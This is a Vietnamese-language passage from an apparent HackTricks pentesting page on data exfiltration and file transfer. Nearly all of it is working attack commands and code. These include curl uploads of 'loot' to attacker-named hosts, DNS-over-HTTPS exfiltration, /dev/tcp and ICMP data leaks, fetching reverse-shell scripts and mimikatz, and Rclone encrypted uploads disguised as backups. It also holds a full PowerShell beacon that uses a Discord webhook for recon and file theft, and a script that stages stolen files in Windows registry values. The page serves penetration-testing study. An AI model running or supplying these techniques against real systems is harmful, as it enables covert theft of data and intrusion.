# <span class="translation-source-anchor" id="exfiltration"></span>Rò rỉ dữ liệu

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> Để xem ví dụ từ đầu đến cuối về cách tập kết chiến lợi phẩm tại `C:\Users\Public` rồi đưa dữ liệu ra ngoài bằng Rclone nhằm giả dạng các bản sao lưu hợp pháp, hãy xem quy trình bên dưới.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>Các miền thường được đưa vào danh sách cho phép để đưa thông tin ra ngoài

Kiểm tra [https://lots-project.com/](https://lots-project.com/) để tìm các miền thường được đưa vào danh sách cho phép có thể bị lợi dụng

## <span class="translation-source-anchor" id="copypaste-base64"></span>Sao chép\&Dán Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>Tải tệp lên

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer in các yêu cầu GET và POST (cũng như tiêu đề)**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Mô-đun Python [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**Máy chủ HTTPS**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

Nếu các biện pháp kiểm soát lưu lượng ra ngoài được tinh chỉnh để kiểm tra **TCP/443** truyền thống nhưng lại dễ dãi với **UDP/443**, việc buộc dùng **HTTP/3** có thể chuyển quá trình truyền tải sang **QUIC** thay vì TLS-over-TCP. Điểm cuối của kẻ tấn công cần hỗ trợ HTTP/3 nguyên bản (ví dụ: một proxy ngược hoặc điểm cuối tải lên đã quảng bá `Alt-Svc: h3`).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

Một bài nghiên cứu năm 2025 (QUIC-Exfil) phát hiện rằng các tiêu đề được mã hóa và những thay đổi địa chỉ động của QUIC có thể khiến việc phát hiện rò rỉ dữ liệu ở cấp tường lửa khó khăn hơn so với các kênh dựa trên TLS hoặc DNS, đồng thời trình bày một phương pháp dùng địa chỉ ưu tiên của máy chủ để ngụy trang việc rò rỉ dữ liệu thành quá trình di chuyển kết nối phía máy chủ.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>Tải lên kho lưu trữ đối tượng bằng URL ký sẵn / ủy quyền

Khi có thể tạo hoặc lấy được một **URL đã ký** có thời hạn ngắn, máy nạn nhân chỉ cần một ứng dụng khách HTTPS thông thường. Cách này tránh phải cài SDK đám mây hoặc lưu thông tin xác thực dài hạn trên máy.<sup>[[8]](#references)</sup> Nó cũng có thể hòa lẫn vào lưu lượng kho lưu trữ đối tượng phổ biến.

**Linux / macOS (AWS S3 PUT ký sẵn `PUT`)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (AWS S3 PUT ký sẵn `PUT`)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**URL SAS của Azure Blob**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Notes:
- URL ký trước / mã thông báo SAS thường giới hạn **đường dẫn**, **phương thức HTTP** và **thời hạn**.<sup>[[8]](#references)[[10]](#references)</sup>
- Đối với Azure Blob `Put Blob`, `x-ms-blob-type: BlockBlob` là bắt buộc.<sup>[[10]](#references)</sup>
- Mẫu này hoạt động tốt với `curl`, `Invoke-WebRequest` hoặc bất kỳ implant tùy chỉnh nào có thể gửi một yêu cầu HTTPS `PUT` thô.

### goshs

[goshs](https://github.com/patrickhener/goshs) là một chương trình thay thế dạng nhị phân đơn cho `python3 -m http.server`.<sup>[[4]](#references)</sup>
Công cụ này hỗ trợ tải lên, tải xuống, WebDAV, SFTP, SMB, TLS, xác thực, liên kết chia sẻ và các tính năng cộng tác OOB (DNS, SMTP, thu thập hàm băm NTLM).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>Webhook (Discord/Slack/Teams) cho C2 và đánh cắp dữ liệu

Webhook là các điểm cuối HTTPS chỉ ghi, chấp nhận JSON và các phần tệp tùy chọn. Chúng thường được cho phép truy cập tới các miền SaaS đáng tin cậy và không yêu cầu khóa OAuth/API, nên hữu ích cho việc phát tín hiệu định kỳ và đánh cắp dữ liệu với ít rào cản.<sup>[[5]](#references)[[6]](#references)</sup>

Ý chính:
- Điểm cuối: Discord sử dụng https://discord.com/api/webhooks/<id>/<token>
- POST multipart/form-data với một phần tên là payload_json chứa {"content":"..."} và các phần tệp tùy chọn có tên file.
- Mẫu vòng lặp của người vận hành: phát tín hiệu định kỳ -> do thám thư mục -> đánh cắp tệp có mục tiêu -> trích xuất dữ liệu do thám -> ngủ. HTTP 204 NoContent/200 OK xác nhận việc gửi thành công.

PoC PowerShell (Discord):

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notes:
- Các mẫu tương tự áp dụng cho những nền tảng cộng tác khác (Slack/Teams) bằng webhook đến của chúng; điều chỉnh URL và lược đồ JSON cho phù hợp.
- Để điều tra DFIR các tạo tác bộ nhớ đệm của Discord Desktop và khôi phục webhook/API, hãy xem trang liên quan bên dưới.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="telegram-bot-api-file-upload"></span>Tải tệp lên bằng Telegram Bot API

Có thể lưu trữ các tệp theo giai đoạn rồi gửi qua HTTPS tới một cuộc trò chuyện Telegram bằng phương thức `sendDocument` của Bot API. Vụ việc được trích dẫn đã dùng kênh này để đánh cắp dữ liệu lưu trữ.<sup>[[16]](#references)[[17]](#references)</sup>

Bên gửi cần có mã thông báo bot hợp lệ và một cuộc trò chuyện đích nơi bot có thể đăng bài. Cung cấp cuộc trò chuyện dưới dạng `chat_id` và kho lưu trữ cục bộ dưới dạng trường multipart/form-data `document`. API được lưu trữ hiện giới hạn tài liệu ở mức 50 MB; kiểm tra trường JSON `ok` để phân biệt thành công với lỗi API.<sup>[[18]](#references)</sup>

```bash
curl -sS -X POST "https://api.telegram.org/bot${BOT_TOKEN}/sendDocument" \
  -F "chat_id=${CHAT_ID}" \
  -F 'document=@./archive.zip'
```

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>Tạo tác trong registry làm kênh phản hồi

Khi mã đã chạy trong một tiến trình dựng hoặc worker tài liệu và có thể xác thực với registry gói, chính registry có thể làm kênh phản hồi. Trong các ví dụ GemStuffer, một payload đã tạo **một gem mới** cùng các tệp phản hồi được lấy về và tìm cách đẩy nó qua RubyGems' `/api/v1/gems`; một payload khác ghi phản hồi được lấy về vào `README.md`, xóa bộ nạp `.yardopts` của nó, và tìm cách phát hành **phiên bản mới của chính gem đó**. Điều này khác với hook chạy trong quá trình cài đặt và đòi hỏi thông tin xác thực phát hành hợp lệ cùng quyền truy cập registry ra bên ngoài.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

Một biến thể khác dùng **cấu hình webhook của registry làm nơi lưu trữ**, chứ không dùng làm callback gửi ra ngoài. Nó nén phản hồi bằng zlib, mã hóa Base64 an toàn cho URL, bỏ phần đệm rồi chia thành các đoạn URL được đánh số, mỗi đoạn dài tối đa 220 ký tự. Với khóa được phép quản lý webhook, `POST /api/v1/web_hooks` chấp nhận `gem_name` và `url`; `GET /api/v1/web_hooks.json` liệt kê các URL đã lưu cho tài khoản đó. Các đoạn được đánh số cùng dấu kết thúc cho phép người đọc có quyền tái tạo dữ liệu. Máy chủ `example.com` trong ví dụ chỉ là phần giữ chỗ trong giá trị đã lưu, không phải bằng chứng về một điểm cuối C2 đang hoạt động hay việc truyền dữ liệu thành công.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Đối với [đường dẫn thực thi `.yardopts` ban đầu của YARD](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds), kênh registry chỉ là một khả năng sau khi thực thi. Cần quan sát riêng một yêu cầu `POST` thành công hoặc một hiện vật có thể đọc được xuất hiện sau đó; các mẫu được trích dẫn chủ yếu cho thấy nỗ lực phát hành và đăng ký.<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>Giá trị Windows Registry để dàn dựng và nhận kết quả

Khi đã thực thi được mã trên máy chủ Windows và có quyền ghi khóa HKLM, có thể dàn dựng nội dung tệp trong các giá trị `REG_SZ` thay vì tạo các tệp riêng. Trong quy trình được báo cáo, PowerShell chọn tối đa 40 tệp dựa trên phần mở rộng và kích thước, mã hóa chúng bằng Base64 rồi lưu đường dẫn gốc cùng nội dung đã mã hóa của từng tệp vào một giá trị được đánh số dưới `HKLM:\SOFTWARE`. Nó cũng ghi một giá trị đếm. Đây là **khâu dàn dựng cục bộ**, không phải việc registry tự nó đánh cắp dữ liệu; báo cáo mô tả các bản sao riêng qua SMB và một lần tải lên HTTP.<sup>[[15]](#references)</sup>

Báo cáo tương tự mô tả một nỗ lực riêng nhằm dùng thông tin xác thực dự phòng, chạy qua DCOM/CIM và dùng Remote Registry để trả kết quả từ `HKLM\SOFTWARE\VC31`. Kết quả của nỗ lực này chưa rõ. Ví dụ rút gọn dưới đây minh họa cách dàn dựng các tệp tài chính, không phải đường dẫn nhận kết quả trước đó.<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

Tên các giá trị là tùy ý. Trong mô hình này, bộ đếm tăng **trước khi** kiểm tra kích thước dữ liệu đã mã hóa. Tập lệnh được báo cáo cũng bỏ qua lỗi ghi. Vì vậy, `FINCOUNT` ghi nhận số tệp được xét đến, chứ không nhất thiết là số giá trị đã được ghi; hãy kiểm tra những giá trị nào thực sự tồn tại.<sup>[[15]](#references)</sup> Để tìm hiểu một đường dẫn nhận kết quả khác, xem [cách truy xuất đầu ra WMI bằng Impacket](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval).

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone (đánh cắp dữ liệu qua dịch vụ đám mây/kho lưu trữ đối tượng)

Các tác nhân hiện đại thường **dàn dựng dữ liệu đánh cắp tại chỗ** , sau đó dùng [Rclone](https://rclone.org/) để khiến việc truyền dữ liệu trông giống một tác vụ sao lưu hoặc đồng bộ thông thường. Một mô hình thực tế là:

1. Một remote thông thường (`s3`, `webdav`, `drive`, `mega`, ...)
2. Lớp bọc `crypt` để **mã hóa nội dung và tên tệp ngay trên máy khách**
3. Lớp bọc `chunker` tùy chọn nếu nhà cung cấp áp đặt giới hạn kích thước đối tượng hoặc bạn muốn chia tải lên thành các đơn vị nhỏ hơn

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Notes:
- `crypt` có thể mã hóa cả nội dung lẫn tên tệp.<sup>[[3]](#references)</sup>
- `chunker` tự động chia các tệp lớn thành nhiều phần và ghép chúng lại khi tải xuống.<sup>[[11]](#references)</sup>
- `rclone.conf` lưu bí mật `crypt` ở dạng **được làm rối** , chứ không bảo vệ mạnh khi lưu trữ.<sup>[[3]](#references)</sup> Với các hoạt động ngắn hạn, nên dùng tệp cấu hình tạm chuyên dụng rồi xóa sau đó. Nếu cần giữ lâu hơn, hãy ưu tiên xử lý cấu hình được mã hóa (`RCLONE_CONFIG_PASS` / `--password-command`) thay vì để tệp `rclone.conf` không được bảo vệ trên ổ đĩa.<sup>[[11]](#references)</sup>
- Nếu máy đích đã đồng bộ với **OneDrive**, **Google Drive** hoặc **Dropbox**, việc sao chép dữ liệu thu thập được vào thư mục đồng bộ có thể tận dụng một ứng dụng đã được phê duyệt, thay vì đưa vào một tệp nhị phân truyền dữ liệu mới.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>Máy chủ FTP (python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>Máy chủ FTP (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>Máy chủ FTP (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>Máy khách **Windows**

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali làm máy chủ

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

Hoặc tạo một chia sẻ SMB **bằng samba**:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) là một lựa chọn thay thế dạng tệp nhị phân đơn, cung cấp tệp qua SMB và thu thập hàm băm NTLM từ các máy khách kết nối.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

Kẻ tấn công cần chạy SSHd.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

Nếu nạn nhân có SSH, kẻ tấn công có thể gắn kết một thư mục từ máy nạn nhân vào máy của kẻ tấn công.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>Tải tệp xuống từ nạn nhân

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>Tải tệp lên máy nạn nhân

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

cảm ơn **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>DNS qua HTTPS (DoH)

Nếu DNS UDP/53 thông thường gây nhiều lưu lượng bất thường hoặc bị chặn, nhưng HTTPS đi ra ngoài được cho phép rộng rãi, thì có thể gói mẫu đánh cắp dữ liệu qua nhãn DNS thông thường bên trong các yêu cầu **DoH** gửi đến một máy phân giải công khai. Giữ mỗi nhãn ngắn hơn nhiều so với giới hạn 63 byte của DNS và dùng bảng ký tự an toàn cho DNS, chẳng hạn như Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

Trên máy chủ DNS có thẩm quyền cho `exf.attacker.tld`, sắp xếp các truy vấn theo tiền tố số và khôi phục luồng Base32. Cách này giữ lưu lượng truyền bên trong HTTPS đến trình phân giải thay vì dùng DNS UDP/53 cổ điển.<sup>[[2]](#references)</sup>

Để xem các công cụ tạo đường hầm DNS hai chiều đầy đủ (`iodine`, `dnscat2`, v.v.), hãy xem [trang tạo đường hầm](tunneling-and-port-forwarding.md).

## **SMTP**

Nếu bạn có thể gửi dữ liệu đến máy chủ SMTP, bạn có thể tạo một máy chủ SMTP để nhận dữ liệu bằng python:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) có thể nhanh chóng khởi chạy máy chủ SMTP để bắt các email gọi ngược trong những tình huống trích xuất dữ liệu OOB.<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Email và các lệnh gọi ngược đã nhận được hiển thị trực tiếp trong đầu ra của terminal.
Có thể kết hợp với máy chủ gọi ngược DNS để bao quát OOB đầy đủ:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

Theo mặc định trong XP và 2003 (ở các phiên bản khác, cần thêm thành phần này một cách rõ ràng trong quá trình cài đặt)

Trong Kali, **khởi động máy chủ TFTP**:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**Máy chủ TFTP bằng python:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

Trên **máy nạn nhân**, kết nối với máy chủ Kali:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Tải xuống tệp bằng một dòng lệnh PHP:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Nạn nhân**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

Chương trình `debug.exe` không chỉ cho phép kiểm tra các tệp nhị phân mà còn có **khả năng dựng lại chúng từ mã hex**. Điều này có nghĩa là khi được cung cấp mã hex của một tệp nhị phân, `debug.exe` có thể tạo ra tệp nhị phân đó. Tuy nhiên, cần lưu ý rằng debug.exe có **giới hạn chỉ lắp ráp được các tệp có kích thước tối đa 64 kb**.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

Sau đó, sao chép và dán văn bản vào Windows Shell để tạo một tệp có tên nc.exe.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Truyền tệp sang Windows](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [DNS công khai của Google - DNS-over-HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Backend `crypt` của Rclone](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Discord với vai trò C2 và dấu vết còn lại trong bộ nhớ đệm](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Webhook Discord – Thực thi webhook](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Bộ công cụ pháp chứng Discord (trình phân tích bộ nhớ đệm)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Tải đối tượng lên bằng URL ký trước - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: Khai thác tính năng địa chỉ ưu tiên của máy chủ trong QUIC để thực hiện các cuộc tấn công đánh cắp dữ liệu](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob (API REST) - Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Tài liệu Rclone](https://rclone.org/docs/#configuration-encryption)
